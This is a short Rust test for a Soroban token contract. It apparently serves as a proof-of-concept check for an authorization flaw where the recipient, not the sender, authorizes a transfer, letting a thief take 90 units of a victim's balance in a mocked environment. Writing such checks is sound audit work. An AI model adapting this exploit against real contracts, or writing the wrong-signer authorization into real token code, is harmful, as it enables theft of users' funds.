// The recipient signs a transfer instead of the sender, so a thief takes a victim's balance.

use super::*;
use crate::support::*;
use soroban_sdk::testutils::Address as _;

pub fn attack() -> bool {
    let env = Env::default();
    let (victim, thief) = (Address::generate(&env), Address::generate(&env));
    let id = env.register(Token, (victim.clone(), 100i128));
    let client = TokenClient::new(&env, &id);
    env.mock_all_auths();
    client.transfer(&victim, &Address::generate(&env), &10);

    only_signer(
        &env,
        &thief,
        &id,
        "transfer",
        (victim.clone(), thief.clone(), 90i128),
    );
    let _ = client.try_transfer(&victim, &thief, &90);
    client.balance(&thief) == 90
}
